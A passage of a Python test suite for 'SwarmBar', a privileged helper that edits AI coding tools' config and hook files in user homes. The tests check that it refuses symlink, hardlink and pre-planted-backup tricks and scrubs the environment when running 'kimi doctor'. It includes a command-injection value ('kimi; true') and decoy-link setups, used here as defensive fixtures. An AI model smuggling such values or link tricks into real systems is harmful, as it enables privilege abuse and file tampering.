                             (".config/opencode/plugins", "../../hop/x")):
            os.symlink(target, os.path.join(self.home, name))
        for foreign, looks in ((self.foreign(), False), (contextlib.nullcontext(), True)):
            with foreign, Touched() as touched:
                for relative in (".claude/settings.json", ".claude-up/settings.json") + helper.ALLOWED[1:]:
                    path = os.path.join(self.home, relative)
                    # The one that no link takes out of the home.
                    if not relative.endswith(".jsonc"):
                        self.assertIsNone(helper.allowed_target(path))
                        self.assertEqual(self.write(path, "mine\n", "absent"),
                                         {"ok": False, "error": "not allowed"})
                        self.assertEqual(helper.remove_file({"path": path}), {"ok": False, "error": "not allowed"})
            # The home's own links are its owner's concern alone.
            self.assertEqual(bool(touched.under(outside)), looks)

    def test_another_users_paths_lead_where_the_homes_own_would(self):
        # By descriptor and never past the home, or by name: the same answer
        # for everything that stays in it, what is not there yet included.
        def linked(name, target):
            os.makedirs(os.path.dirname(os.path.join(self.home, name)), exist_ok=True)
            os.symlink(target, os.path.join(self.home, name))
        alias = os.path.join(self.root, "alias")
        os.symlink(self.home, alias)
        self.put("dot/claude/settings.json", "{}\n")
        self.put("dot/kimi/config.toml", "x\n")
        self.put(".claude-file", "no directory\n")
        linked(".claude", "dot/claude")
        linked(".claude-a", os.path.join(self.home, ".claude-real"))
        linked(".claude-b/settings.json", "../.claude-gone/settings.json")
        linked(".claude-c", ".claude-gone/../.claude-d/.")
        linked(".claude-e", "../" + os.path.basename(self.home) + "/.claude-gone")
        linked(".claude-f", "dot/../../u//.claude-gone/")
        linked(".claude-loop", ".claude-loop")
        linked(".claude-many", "./" * 300 + ".claude-gone")
        linked(".kimi-code", "dot/kimi")
        linked(".bearcode/config.toml", "../.kimi-code/config.toml")
        linked(".config", ".config-real")
        linked(".swarmbar", ".")
        names = ["settings.json"] + sorted(name for name in os.listdir(self.home) if name.startswith(".claude"))
        paths = [os.path.join(home, relative) for home in (self.home, alias) for relative in
                 [name + "/settings.json" for name in names] + list(helper.ALLOWED[1:])
                 + [".claude//./settings.json", ".claude-new/settings.json", "dot/claude/settings.json"]]
        for home in (self.home, alias):
            with mock.patch.dict(os.environ, {"SWARMBAR_HELPER_HOMES": home}):
                own = [helper.allowed_target(path) for path in paths]
                with self.foreign():
                    self.assertEqual([helper.allowed_target(path) for path in paths], own)
            allowed = dict((os.path.relpath(found[1], self.home), found[0]) for found in own if found)
            self.assertEqual(set(allowed), {".claude-gone/settings.json", ".claude-real/settings.json",
                                            ".claude-d/settings.json", ".claude-file/settings.json",
                                            ".claude-new/settings.json"})
            self.assertEqual(set(allowed.values()), {home})

    def test_backup_named_claude_root_is_refused(self):
        for name in (".claude-old", ".claude.pre-symlink-backup", ".claude.bak"):
            path = self.put(name + "/settings.json", "{}\n")
            self.assertIsNone(helper.allowed_target(path), name)
            self.assertEqual(self.write(path, "x\n", sha("{}\n")),
                             {"ok": False, "error": "not allowed"})
        live = self.put(".claude-work/settings.json", "{}\n")
        self.assertTrue(self.write(live, "x\n", sha("{}\n"))["written"])

    def test_backup_taken_once(self):
        path = self.put(".claude/settings.json", "one\n", 0o640)
        first = self.write(path, "two\n", sha("one\n"))
        self.assertEqual(first, {"ok": True, "written": True, "backup": path + ".backup-swarmbar"})
        second = self.write(path, "three\n", sha("two\n"))
        self.assertEqual(second["backup"], path + ".backup-swarmbar")
        self.assertEqual(self.read(path), "three\n")
        # The backup is the file as it was before SwarmBar first touched it.
        self.assertEqual(self.read(path + ".backup-swarmbar"), "one\n")
        self.assertEqual(stat.S_IMODE(os.stat(path + ".backup-swarmbar").st_mode), 0o640)
        # The written file keeps its own mode; mode is only for new files.
        self.assertEqual(stat.S_IMODE(os.stat(path).st_mode), 0o640)

    def test_hardlink_partner_sees_write(self):
        path = self.put(".kimi-code/config.toml", "old\n")
        partner = os.path.join(self.root, "profile-config.toml")
        os.link(path, partner)
        inode = os.stat(path).st_ino
        self.assertTrue(self.write(path, "new\n", sha("old\n"))["written"])
        self.assertEqual(self.read(partner), "new\n")
        self.assertEqual(os.stat(path).st_ino, inode)
        self.assertEqual(os.stat(path).st_nlink, 2)

    def test_failed_write_restores_backup(self):
        path = self.put(".kimi-code/config.toml", "original\n")
        real_write = helper._STEPS["write_bytes"]
        calls = []

        def failing_once(handle, data):
            calls.append(data)
            if len(calls) == 1:
                # Half a write, then the disk gives out.
                handle.seek(0)
                handle.truncate()
                handle.write(data[:3])
                raise OSError(28, "No space left on device")
            real_write(handle, data)
        with mock.patch.dict(helper._STEPS, {"write_bytes": failing_once}):
            result = self.write(path, "replacement\n", sha("original\n"))
        self.assertFalse(result["ok"])
        self.assertIn("No space left on device", result["error"])
        self.assertEqual(self.read(path), "original\n")
        self.assertEqual(self.read(path + ".backup-swarmbar"), "original\n")

    def test_failed_new_file_leaves_nothing(self):
        path = os.path.join(self.home, ".swarmbar", "swarmbar-remote-hook.sh")

        def failing(handle, data):
            raise OSError(28, "No space left on device")
        with mock.patch.dict(helper._STEPS, {"write_bytes": failing}):
            result = self.write(path, "#!/bin/sh\n", "absent", 0o700)
        self.assertFalse(result["ok"])
        self.assertFalse(os.path.lexists(path))

    def test_new_file_is_created_with_its_mode(self):
        path = os.path.join(self.home, ".swarmbar", "swarmbar-remote-hook.sh")
        result = self.write(path, "#!/bin/sh\n", "absent", 0o700)
        self.assertEqual(result, {"ok": True, "written": True, "backup": None})
        self.assertEqual(self.read(path), "#!/bin/sh\n")
        self.assertEqual(stat.S_IMODE(os.stat(path).st_mode), 0o700)
        # The bridge directory it made is the 700 one the hook steps require.
        self.assertEqual(stat.S_IMODE(os.stat(os.path.dirname(path)).st_mode), 0o700)
        self.assertFalse(os.path.lexists(path + ".backup-swarmbar"))

    def test_write_as_dropped_owner_runs_in_a_child(self):
        # As root every write runs in a child started as the home's owner.
        # Run as an ordinary user here the child keeps this uid, but the
        # child and its protocol are the real thing.
        settings = self.put(".claude/settings.json", "{}\n")
        script = os.path.join(self.home, ".swarmbar", "swarmbar-remote-hook.sh")
        with mock.patch.object(helper, "STEP_CHILD", True), \
                mock.patch.object(subprocess, "Popen", wraps=subprocess.Popen) as spawn:
            self.assertEqual(self.write(settings, '{"hooks": {}}\n', sha("{}\n")),
                             {"ok": True, "written": True, "backup": settings + ".backup-swarmbar"})
            self.assertEqual(self.write(script, "#!/bin/sh\n", "absent", 0o700)["backup"], None)
            self.assertEqual(self.write(settings, "x\n", sha("{}\n")),
                             {"ok": False, "error": "changed"})
            self.assertEqual(helper.remove_file({"path": script}), {"ok": True, "removed": True})
        self.assertEqual(spawn.call_count, 4)
        for call in spawn.call_args_list:
            argv = call.args[0]
            self.assertEqual(argv[1:4], ["-I", "-S", "-c"])
            self.assertIn(argv[5], ("write", "remove"))
            self.assertEqual(call.kwargs.get("umask"), 0o177)
        self.assertEqual(self.read(settings), '{"hooks": {}}\n')
        self.assertEqual(self.read(settings + ".backup-swarmbar"), "{}\n")
        self.assertFalse(os.path.lexists(script))

    def test_write_never_changes_ownership(self):
        path = self.put(".claude/settings.json", "{}\n")
        refuse = mock.Mock(side_effect=AssertionError("ownership changed"))
        with mock.patch.object(os, "chown", refuse), mock.patch.object(os, "fchown", refuse), \
                mock.patch.object(os, "lchown", refuse):
            self.assertTrue(self.write(path, "x\n", sha("{}\n"))["written"])
        refuse.assert_not_called()

    def test_remove_only_bridge_files(self):
        plugin = self.put(".config/opencode/plugins/swarmbar-remote.js", "// plugin\n")
        hook = self.put(".swarmbar/swarmbar-remote-kimi-hook.sh", "#!/bin/sh\n")
        settings = self.put(".claude/settings.json", "{}\n")
        self.assertEqual(helper.remove_file({"path": plugin}), {"ok": True, "removed": True})
        self.assertEqual(helper.remove_file({"path": hook}), {"ok": True, "removed": True})
        self.assertFalse(os.path.lexists(plugin) or os.path.lexists(hook))
        # Already gone is done, so undo can run twice.
        self.assertEqual(helper.remove_file({"path": plugin}), {"ok": True, "removed": False})
        self.assertEqual(helper.remove_file({"path": settings}),
                         {"ok": False, "error": "not allowed"})
        self.assertTrue(os.path.exists(settings))

    # SwarmBar's own bridge files, relative to a home.
    OWN = (".swarmbar/swarmbar-remote-hook.sh", ".swarmbar/swarmbar-remote-kimi-hook.sh",
           ".config/opencode/plugins/swarmbar-remote.js")

    def test_own_bridge_files_are_replaced_without_a_backup(self):
        # An update left a copy of SwarmBar's own old script beside the new
        # one, and nothing ever took it away again. Through a step child, as
        # root makes the change, and in this process.
        for child in (None, True):
            for relative in self.OWN:
                path = self.put(relative, "old\n", 0o700)
                with mock.patch.object(helper, "STEP_CHILD", child):
                    self.assertEqual(self.write(path, "new\n", sha("old\n")),
                                     {"ok": True, "written": True, "backup": None})
                self.assertEqual(self.read(path), "new\n")
                self.assertEqual(os.listdir(os.path.dirname(path)), [os.path.basename(path)])
                self.assertEqual(stat.S_IMODE(os.stat(path).st_mode), 0o700)
                os.unlink(path)
        # It is still only written over what the plan was made against.
        path = self.put(self.OWN[0], "edited\n")
        self.assertEqual(self.write(path, "new\n", sha("old\n")), {"ok": False, "error": "changed"})
        self.assertEqual(self.read(path), "edited\n")

    def test_a_link_where_an_own_files_backup_was_holds_up_no_update(self):
        # Nothing is written there any more, so what is there is not asked
        # about, and is left as it is.
        path = self.put(self.OWN[0], "old\n")
        decoy = self.put("decoy", "decoy\n")
        os.symlink(decoy, path + ".backup-swarmbar")
        self.assertTrue(self.write(path, "new\n", sha("old\n"))["ok"])
        self.assertEqual(self.read(decoy), "decoy\n")
        self.assertTrue(os.path.islink(path + ".backup-swarmbar"))

    def test_a_failed_update_of_an_own_file_puts_the_old_one_back(self):
        path = self.put(self.OWN[0], "old\n")
        real_write = helper._STEPS["write_bytes"]
        for fails, error, text in ((1, "restored", "old\n"), (2, "not restored", "ne")):
            calls = []

            def failing(handle, data):
                calls.append(data)
                if len(calls) > fails:
                    return real_write(handle, data)
                handle.seek(0)
                handle.truncate()
                handle.write(b"ne")
                raise OSError(28, "No space left on device")
            with mock.patch.dict(helper._STEPS, {"write_bytes": failing}):
                result = self.write(path, "new\n", sha("old\n"))
            # No backup was taken, so none is named.
            self.assertEqual(result, {"ok": False, "error": "write failed: No space left on device; " + error})
            self.assertEqual(self.read(path), text)
            self.assertFalse(os.path.lexists(path + ".backup-swarmbar"))

    def test_removing_an_own_file_takes_an_older_versions_backup_along(self):
        for child in (None, True):
            with mock.patch.object(helper, "STEP_CHILD", child):
                for relative in self.OWN:
                    path = self.put(relative, "new\n")
                    self.put(relative + ".backup-swarmbar", "old\n")
                    self.assertEqual(helper.remove_file({"path": path}), {"ok": True, "removed": True})
                    self.assertEqual(os.listdir(os.path.dirname(path)), [])
                    # And where an earlier undo removed only the file.
                    self.put(relative + ".backup-swarmbar", "old\n")
                    self.assertEqual(helper.remove_file({"path": path}), {"ok": True, "removed": False})
                    self.assertEqual(os.listdir(os.path.dirname(path)), [])

    def test_removing_an_own_file_leaves_what_is_no_backup(self):
        # A link or a folder there is nothing SwarmBar made, and no reason
        # to leave the file itself in place. Nor does anything else go.
        path = self.put(self.OWN[0], "new\n")
        beside = self.put(self.OWN[0] + ".mine", "mine\n")
        decoy = self.put("decoy", "decoy\n")
        os.symlink(decoy, path + ".backup-swarmbar")
        self.assertEqual(helper.remove_file({"path": path}), {"ok": True, "removed": True})
        self.assertTrue(os.path.islink(path + ".backup-swarmbar"))
        self.assertEqual(self.read(decoy), "decoy\n")
        os.unlink(path + ".backup-swarmbar")
        os.mkdir(path + ".backup-swarmbar")
        self.put(self.OWN[0], "new\n")
        self.assertEqual(helper.remove_file({"path": path}), {"ok": True, "removed": True})
        self.assertTrue(os.path.isdir(path + ".backup-swarmbar"))
        self.assertEqual(self.read(beside), "mine\n")
        # What is not a file itself is refused, and then nothing goes.
        os.rmdir(path + ".backup-swarmbar")
        self.put(self.OWN[0] + ".backup-swarmbar", "old\n")
        os.mkdir(path)
        self.assertEqual(helper.remove_file({"path": path}), {"ok": False, "error": "not allowed"})
        self.assertEqual(self.read(path + ".backup-swarmbar"), "old\n")

    def test_a_configs_backup_outlives_everything(self):
        # It is the owner's file as it was, and nothing here deletes one.
        settings = self.put(".claude/settings.json", "one\n")
        script = self.put(self.OWN[0], "old\n")
        self.assertEqual(self.write(settings, "two\n", sha("one\n"))["backup"], settings + ".backup-swarmbar")
        self.write(script, "new\n", sha("old\n"))
        self.write(settings, "one\n", sha("two\n"))
        self.assertEqual(helper.remove_file({"path": script})["removed"], True)
        for path in (settings, settings + ".backup-swarmbar"):
            self.assertEqual(helper.remove_file({"path": path}), {"ok": False, "error": "not allowed"})
        self.assertEqual(self.read(settings + ".backup-swarmbar"), "one\n")

    def test_mode_1777_dir_is_not_a_home(self):
        shared = os.path.join(self.root, "Shared")
        os.makedirs(shared)
        os.chmod(shared, 0o1777)
        sibling = os.path.join(self.root, "v")
        os.makedirs(sibling)
        entry = mock.Mock(pw_dir=self.home)
        env = dict(os.environ)
        env.pop("SWARMBAR_HELPER_HOMES")
        with mock.patch.dict(os.environ, env, clear=True), \
                mock.patch("pwd.getpwuid", return_value=entry), \
                mock.patch.object(helper, "home_candidates",
                                  return_value=[shared, sibling, self.home]):
            # Shared is writable by all; the sibling is this user's but not
            # the home passwd names.
            self.assertEqual(helper.home_dirs(), [self.home])
            os.chmod(self.home, 0o775)
            self.assertEqual(helper.home_dirs(), [])
        os.chmod(self.home, 0o755)

    def test_intermediate_symlink_is_refused(self):
        real = self.put("elsewhere/opencode/opencode.json", "{}\n")
        os.symlink(os.path.join(self.home, "elsewhere"), os.path.join(self.home, ".config"))
        linked = os.path.join(self.home, ".config", "opencode", "opencode.json")
        self.assertEqual(self.write(linked, "x\n", sha("{}\n")),
                         {"ok": False, "error": "not allowed"})
        # The child's own walk refuses it too, as it would a link swapped in
        # after the parent resolved the path.
        job = {"home": self.home, "target": linked}
        with self.assertRaises(helper._STEPS["Refused"]):
            helper._STEPS["walk_to_parent"](job, False)
        self.assertEqual(self.read(real), "{}\n")

    def test_claude_dir_symlinked_out_of_home_is_refused(self):
        outside = os.path.join(self.root, "outside-claude")
        os.makedirs(outside)
        with open(os.path.join(outside, "settings.json"), "w") as handle:
            handle.write("{}\n")
        os.symlink(outside, os.path.join(self.home, ".claude"))
        path = os.path.join(self.home, ".claude", "settings.json")
        self.assertIsNone(helper.allowed_target(path))
        self.assertEqual(self.write(path, "x\n", sha("{}\n")), {"ok": False, "error": "not allowed"})
        self.assertEqual(self.read(os.path.join(outside, "settings.json")), "{}\n")

    def test_writable_directory_on_the_way_is_refused(self):
        path = self.put(".kimi-code/config.toml", "old\n")
        os.chmod(os.path.dirname(path), 0o777)
        self.assertEqual(self.write(path, "new\n", sha("old\n")),
                         {"ok": False, "error": "not allowed"})
        self.assertEqual(self.read(path), "old\n")

    def test_hardlink_to_another_owners_file_is_refused(self):
        theirs = os.path.join(self.root, "someone-elses")
        with open(theirs, "w") as handle:
            handle.write("theirs\n")
        os.makedirs(os.path.join(self.home, ".kimi-code"))
        path = os.path.join(self.home, ".kimi-code", "config.toml")
        os.link(theirs, path)
        inode = os.stat(theirs).st_ino
        real_fstat = os.fstat

        def owned_by_another(fd):
            info = real_fstat(fd)
            if info.st_ino != inode:
                return info
            values = list(tuple(info))
            values[4] = info.st_uid + 1
            return os.stat_result(values)
        with mock.patch.object(os, "fstat", owned_by_another):
            self.assertEqual(self.write(path, "mine\n", sha("theirs\n")),
                             {"ok": False, "error": "not allowed"})
        self.assertEqual(self.read(theirs), "theirs\n")
        self.assertFalse(os.path.lexists(path + ".backup-swarmbar"))

    def test_preplanted_backup_symlink_is_refused(self):
        path = self.put(".kimi-code/config.toml", "old\n")
        decoy = os.path.join(self.root, "decoy")
        with open(decoy, "w") as handle:
            handle.write("decoy\n")
        os.symlink(decoy, path + ".backup-swarmbar")
        self.assertEqual(self.write(path, "new\n", sha("old\n")),
                         {"ok": False, "error": "backup path is not a file"})
        self.assertEqual(self.read(path), "old\n")
        self.assertEqual(self.read(decoy), "decoy\n")
        # A directory there is no backup either.
        os.unlink(path + ".backup-swarmbar")
        os.mkdir(path + ".backup-swarmbar")
        self.assertEqual(self.write(path, "new\n", sha("old\n"))["error"],
                         "backup path is not a file")

    def test_requests_reach_the_writers(self):
        path = self.put(".claude/settings.json", "{}\n")
        stdin = io.StringIO(json.dumps({"id": 1, "cmd": "write_file", "path": path,
                                        "content_b64": encoded("x\n"),
                                        "expect_sha256": sha("{}\n"), "mode": 0o644}) + "\n"
                            + json.dumps({"id": 2, "cmd": "remove_file", "path": path}) + "\n"
                            + json.dumps({"id": 3, "cmd": "kimi_events", "binary": "kimi; true",
                                          "home": self.home})
                            + "\n")
        stdout = io.StringIO()
        helper.main(stdin, stdout)
        replies = [json.loads(line) for line in stdout.getvalue().splitlines()]
        self.assertEqual(replies[0], {"ok": True, "written": True,
                                      "backup": path + ".backup-swarmbar", "id": 1})
        self.assertEqual(replies[1], {"ok": False, "error": "not allowed", "id": 2})
        self.assertIsNone(replies[2]["events"])
        self.assertEqual(replies[2]["id"], 3)


DOCTOR_ERROR = (
    "Kimi doctor found 1 issue.\n"
    "\n"
    "ERROR config.toml  /tmp/sbk-x/config.toml\n"
    "  Invalid configuration in /tmp/sbk-x/config.toml.\n"
    "  Validation issues:\n"
    '    hooks[0].event: Invalid option: expected one of "PreToolUse"|"PostToolUse"|'
    '"PermissionRequest"|"PermissionResult"|"UserPromptSubmit"|"Stop"|"SessionStart"|'
    '"SessionEnd"|"Notification"\n'
    "SKIP tui.toml     /tmp/sbk-x/tui.toml\n"
    "  File does not exist; built-in defaults will apply.\n"
)


class KimiEventsTests(unittest.TestCase):
    """kimi_events asks a Kimi-family build which hook events it accepts."""

    def setUp(self):
        self.root = os.path.realpath(tempfile.mkdtemp(dir="/tmp", prefix="sbk-"))
        self.addCleanup(shutil.rmtree, self.root, True)
        self.home = os.path.join(self.root, "u")
        self.bin = os.path.join(self.root, "bin")
        os.makedirs(self.home)
        os.makedirs(self.bin)
        self.kimi = self.executable(os.path.join(self.bin, "kimi"), "#!/bin/sh\nexit 1\n")
        env = mock.patch.dict(os.environ, {"SWARMBAR_HELPER_HOMES": self.home,
                                           "PATH": self.bin + os.pathsep + "/usr/bin:/bin",
                                           "SBK_SECRET": "must not reach doctor"})
        env.start()
        self.addCleanup(env.stop)

    def executable(self, path, text):
        os.makedirs(os.path.dirname(path), exist_ok=True)
        with open(path, "w") as handle:
            handle.write(text)
        os.chmod(path, 0o755)
        return path

    def events(self, binary="kimi", home=None):
        return helper.kimi_events({"binary": binary, "home": home or self.home})

    def recording(self, seen, text=DOCTOR_ERROR):
        def doctor(argv, timeout=5, input=None, **options):
            seen["argv"], seen["timeout"], seen["options"] = list(argv), timeout, options
            seen["home"] = options["env"]["KIMI_CODE_HOME"]
            with open(os.path.join(seen["home"], "config.toml")) as handle:
                seen["config"] = handle.read()
            return completed(argv, 1, text)
        return doctor

    def test_kimi_events_parses_accepted_list(self):
        seen = {}
        with mock.patch.object(helper, "run_command", self.recording(seen)):
            result = self.events()
        self.assertEqual(result, {"events": [
            "PreToolUse", "PostToolUse", "PermissionRequest", "PermissionResult",
            "UserPromptSubmit", "Stop", "SessionStart", "SessionEnd", "Notification"]})
        self.assertEqual(seen["argv"], [self.kimi, "doctor"])
        self.assertEqual(seen["timeout"], 15)
        self.assertIn('event = "SwarmBarProbeEvent"', seen["config"])
        self.assertEqual(seen["config"].count("[[hooks]]"), 1)
        self.assertFalse(os.path.exists(seen["home"]))

    def test_doctor_runs_the_vetted_realpath_in_a_scrubbed_environment(self):
        real = self.executable(os.path.join(self.root, "dist", "kimi-code"), "#!/bin/sh\n")
        os.symlink(real, os.path.join(self.bin, "kimi-code"))
        seen = {}
        with mock.patch.object(helper, "run_command", self.recording(seen)):
            self.assertIsNotNone(self.events(os.path.join(self.bin, "kimi-code"))["events"])
        self.assertEqual(seen["argv"][0], real)
        env = seen["options"]["env"]
        self.assertEqual(set(env) - {"LANG"}, {"PATH", "HOME", "KIMI_CODE_HOME"})
        self.assertEqual(env["HOME"], self.home)
        self.assertTrue(seen["options"]["start_new_session"])
        self.assertNotIn("user", seen["options"])

    def test_bearcode_bundle_is_a_family_build(self):
        bundle = self.executable(os.path.join(
            self.root, "bearcode-cli", "apps", "kimi-code", "dist", "main.mjs"), "#!/bin/sh\n")
        link = os.path.join(self.bin, "bc")
        os.symlink(bundle, link)
        seen = {}
        with mock.patch.object(helper, "run_command", self.recording(seen)):
            self.assertIsNotNone(self.events(link)["events"])
        self.assertEqual(seen["argv"][0], bundle)

    def test_parser_takes_other_quoting_and_separators(self):
        self.assertEqual(helper.accepted_events(
            "hooks[0].event: expected one of 'PreToolUse', 'Stop', 'SessionEnd'"),
            ["PreToolUse", "Stop", "SessionEnd"])
        self.assertEqual(helper.accepted_events(
            "Invalid enum value. Expected one of: PreToolUse, Stop or Notification."),
            ["PreToolUse", "Stop", "Notification"])
        self.assertEqual(helper.accepted_events(
            "\x1b[31mhooks[0].event\x1b[0m: expected one of [\"Stop\", \"SessionEnd\"]"),
            ["Stop", "SessionEnd"])
        self.assertIsNone(helper.accepted_events("Kimi doctor found no issues.\n"))
        self.assertIsNone(helper.accepted_events(""))

    def test_kimi_events_reports_what_it_could_not_learn(self):
        quiet = lambda argv, timeout=5, input=None, **options: completed(argv, 0, "No issues.\n")
        with mock.patch.object(helper, "run_command", quiet):
            result = self.events()
        self.assertIsNone(result["events"])
        self.assertTrue(result["error"])

        def slow(argv, timeout=5, input=None, **options):
            raise subprocess.TimeoutExpired(argv, timeout)
        with mock.patch.object(helper, "run_command", slow):
            result = self.events()
        self.assertIsNone(result["events"])
        self.assertIn("time", result["error"])

    def test_kimi_events_rejects_bad_binary(self):
        plain = os.path.join(self.root, "other", "kimi")
        os.makedirs(os.path.dirname(plain))
        with open(plain, "w") as handle:
            handle.write("#!/bin/sh\n")
        os.chmod(plain, 0o644)
        runner = mock.Mock(side_effect=AssertionError("ran"))
        with mock.patch.object(helper, "run_command", runner):
            for bad in ("kimi; true", "../kimi", "bin/kimi", "python3", "/nonexistent/kimi",
                        plain, "/bin/sh", "", None, ["kimi"]):
                result = self.events(bad)
                self.assertIsNone(result["events"], bad)
                self.assertTrue(result["error"], bad)
            # And a home that is not one.
            for home in (self.root, "/", os.path.join(self.home, "missing")):
                self.assertEqual(self.events(home=home)["error"], "not a home")
        runner.assert_not_called()

    def test_root_runs_for_another_home_only_a_build_its_owner_or_root_controls(self):
        # The build is this test's user's, the home another user's: run as
        # that user it would be one account's program in another's name.
        me = os.geteuid()
        runner = mock.Mock(side_effect=AssertionError("ran"))
        with mock.patch.object(os, "geteuid", return_value=0), \
                mock.patch.object(helper, "home_owner", return_value=("bob", me + 1, me + 1)), \
                mock.patch.object(helper, "run_command", runner):
            result = self.events()
        self.assertIsNone(result["events"])
        self.assertIn("will not run", result["error"])
        runner.assert_not_called()

        # A link the home's owner could not have placed is refused even
        # when the file it leads to is theirs.
        link = os.path.join(self.root, "elsewhere", "kimi")
        os.makedirs(os.path.dirname(link))
        os.symlink(self.kimi, link)
        trusted = lambda path, uid: uid == me and not path.startswith(os.path.dirname(link))
        with mock.patch.object(os, "geteuid", return_value=0), \
                mock.patch.object(helper, "path_trusted_for", side_effect=trusted), \
                mock.patch.object(helper, "run_command", runner):
            self.assertIsNone(self.events(link)["events"])
        runner.assert_not_called()

    def test_narrow_rule_runs_doctor_only_for_the_callers_own_home(self):
        me = os.geteuid()
        runner = mock.Mock(side_effect=AssertionError("ran"))
        with mock.patch.object(os, "geteuid", return_value=0), \
                mock.patch.object(helper, "narrow_rule_run", return_value=True), \
                mock.patch.dict(os.environ, {"SUDO_UID": str(me + 1)}), \
                mock.patch.object(helper, "path_trusted_for", return_value=True), \
                mock.patch.object(helper, "run_command", runner):
            result = self.events()
        self.assertIsNone(result["events"])
        self.assertIn("sudo rule", result["error"])
        runner.assert_not_called()
        seen = {}
        with mock.patch.object(os, "geteuid", return_value=0), \
                mock.patch.object(helper, "narrow_rule_run", return_value=True), \
                mock.patch.dict(os.environ, {"SUDO_UID": str(me)}), \
                mock.patch.object(helper, "path_trusted_for", return_value=True), \
                mock.patch.object(helper, "run_command", self.recording(seen)):
            self.assertIsNotNone(self.events()["events"])

    def test_root_runs_doctor_as_the_home_owner(self):
        seen = {}
        with mock.patch.object(os, "geteuid", return_value=0), \
                mock.patch.object(helper, "path_trusted_for",
                                  lambda path, uid: uid == os.stat(self.home).st_uid), \
                mock.patch.object(helper, "run_command", self.recording(seen)):
            self.assertIsNotNone(self.events()["events"])
        self.assertEqual(seen["options"]["user"], os.stat(self.home).st_uid)
        self.assertEqual(seen["options"]["group"], helper.home_owner(self.home)[2])
        # Never root's PATH: the system's, then the owner's own bin dirs.
        self.assertEqual(seen["options"]["env"]["PATH"], ":".join([
            "/usr/local/bin", "/usr/bin", "/bin",
            os.path.join(self.home, ".local", "bin"), os.path.join(self.home, ".bun", "bin")]))

    def test_root_home_runs_only_a_build_only_root_can_change(self):
        runner = mock.Mock(side_effect=AssertionError("ran"))
        with mock.patch.object(os, "geteuid", return_value=0), \
                mock.patch.object(helper, "home_owner", return_value=("root", 0, 0)), \
                mock.patch.object(helper, "run_command", runner):
            # The build here is this test's, not root's alone.
            self.assertIsNone(self.events()["events"])
        runner.assert_not_called()
        seen = {}
        with mock.patch.object(os, "geteuid", return_value=0), \
                mock.patch.object(helper, "home_owner", return_value=("root", 0, 0)), \
                mock.patch.object(helper, "root_only_path", return_value=True), \
                mock.patch.object(helper, "run_command", self.recording(seen)):
            self.assertIsNotNone(self.events()["events"])
        self.assertNotIn("user", seen["options"])
        self.assertFalse(helper.root_only_path(self.kimi))

    def test_kimi_events_against_a_fake_build(self):
        # The real run_command against a script standing in for kimi, which
        # answers only when it finds the probe config where it was told to.
        fake = self.executable(os.path.join(self.root, "dist", "kimi-code"),
            "#!/bin/sh\n"
            '[ "$1" = doctor ] || exit 2\n'
            '[ -z "$SBK_SECRET" ] || exit 4\n'
            'grep -q \'event = "SwarmBarProbeEvent"\' "$KIMI_CODE_HOME/config.toml" || exit 3\n'
            'echo "$KIMI_CODE_HOME" > "%s/home-was"\n'
            "echo 'hooks[0].event: Invalid option: expected one of \"Stop\"|\"SessionEnd\"'\n"
            "exit 1\n" % self.root)
        self.assertEqual(self.events(fake), {"events": ["Stop", "SessionEnd"]})
        with open(os.path.join(self.root, "home-was")) as handle:
            self.assertFalse(os.path.exists(handle.read().strip()))

    def test_timeout_kills_the_whole_process_group(self):
        pidfile = os.path.join(self.root, "grandchild")
        script = self.executable(os.path.join(self.root, "slow"),
                                 "#!/bin/sh\nsleep 30 &\necho $! > %s\nwait\n" % pidfile)
        with self.assertRaises(subprocess.TimeoutExpired):
            helper.run_command([script], timeout=1, start_new_session=True)
        with open(pidfile) as handle:
            grandchild = int(handle.read())

        def gone():
            try:
                os.kill(grandchild, 0)
            except ProcessLookupError:
                return True
            # A zombie until init reaps it still counts as killed.
            state = subprocess.run(["ps", "-o", "stat=", "-p", str(grandchild)],
                                   stdout=subprocess.PIPE).stdout.strip()
            return state.startswith(b"Z") or not state
        self.assertTrue(wait_until(gone, 5))

    def detaching_script(self, pidfile, keep_stdout):
        """A doctor stand-in whose grandchild leaves the process group with
        setsid, as a daemonizing node tool can, and writes its pid."""
        detach = ("import os, sys, time\n"
                  "os.setsid()\n"
                  "open(%r, 'w').write(str(os.getpid()))\n"
                  "time.sleep(20)\n" % pidfile)
        helper_py = self.executable(os.path.join(self.root, "detach.py"), detach)
        redirect = "" if keep_stdout else " >/dev/null 2>&1"
        return self.executable(os.path.join(self.root, "doctor"),
                               "#!/bin/sh\n%s %s%s &\nsleep %s\n"
                               % (sys.executable, helper_py, redirect, "30" if keep_stdout else "0"))

    def grandchild(self, pidfile):
        """The grandchild's pid, or None when it was killed before it could
        write one, which on a loaded host is the cleanup winning the race.
        None only once nothing is left running the script."""
        if not wait_until(lambda: os.path.exists(pidfile) and open(pidfile).read(), 5):
            script = os.path.join(self.root, "detach.py")
            self.assertFalse(self.running(script), "no pid written, yet %s still runs" % script)
            return None
        pid = int(open(pidfile).read())

        def cleanup():
            try:
                os.kill(pid, signal.SIGKILL)
            except OSError:
                pass
        self.addCleanup(cleanup)
        return pid

    def running(self, script):
        """Whether any process's arguments name `script`."""
        listing = subprocess.run(["ps", "-axo", "args="], stdout=subprocess.PIPE, check=False)
        return any(script in line for line in listing.stdout.decode("utf-8", "replace").splitlines())

    def test_a_detached_grandchild_holding_the_pipe_cannot_stall_the_call(self):
        pidfile = os.path.join(self.root, "detached")
        script = self.detaching_script(pidfile, keep_stdout=True)
        started = time.monotonic()
        with self.assertRaises(subprocess.TimeoutExpired):
            helper.run_command([script], timeout=1, start_new_session=True, env={"PATH": "/usr/bin:/bin"})
        self.assertLess(time.monotonic() - started, 8)
        self.grandchild(pidfile)

    @unittest.skipUnless(os.path.isdir("/proc/self"), "finds stray processes through /proc")
    def test_a_detached_grandchild_does_not_outlive_the_call(self):
        for keep in (True, False):
            pidfile = os.path.join(self.root, "detached-%s" % keep)
            script = self.detaching_script(pidfile, keep_stdout=keep)
            try:
                helper.run_command([script], timeout=2, start_new_session=True,
                                   env={"PATH": "/usr/bin:/bin"})
            except subprocess.TimeoutExpired:
                pass
            pid = self.grandchild(pidfile)
            if pid is None:
                continue

            def gone():
                try:
                    os.kill(pid, 0)
                except ProcessLookupError:
                    return True
                with open("/proc/%d/stat" % pid) as handle:
                    return handle.read().split(")")[-1].split()[0] == "Z"
            self.assertTrue(wait_until(gone, 5), keep)

    def swapped(self, swap):
        """kimi_events as root for this test's home, with `swap` called on
        the directory it makes as soon as it exists, as whoever owns the
        directory above it could. Returns the reply."""
        real = tempfile.mkdtemp

        def mkdtemp(*args, **kwargs):
            made = real(*args, **dict(kwargs, dir=self.root))
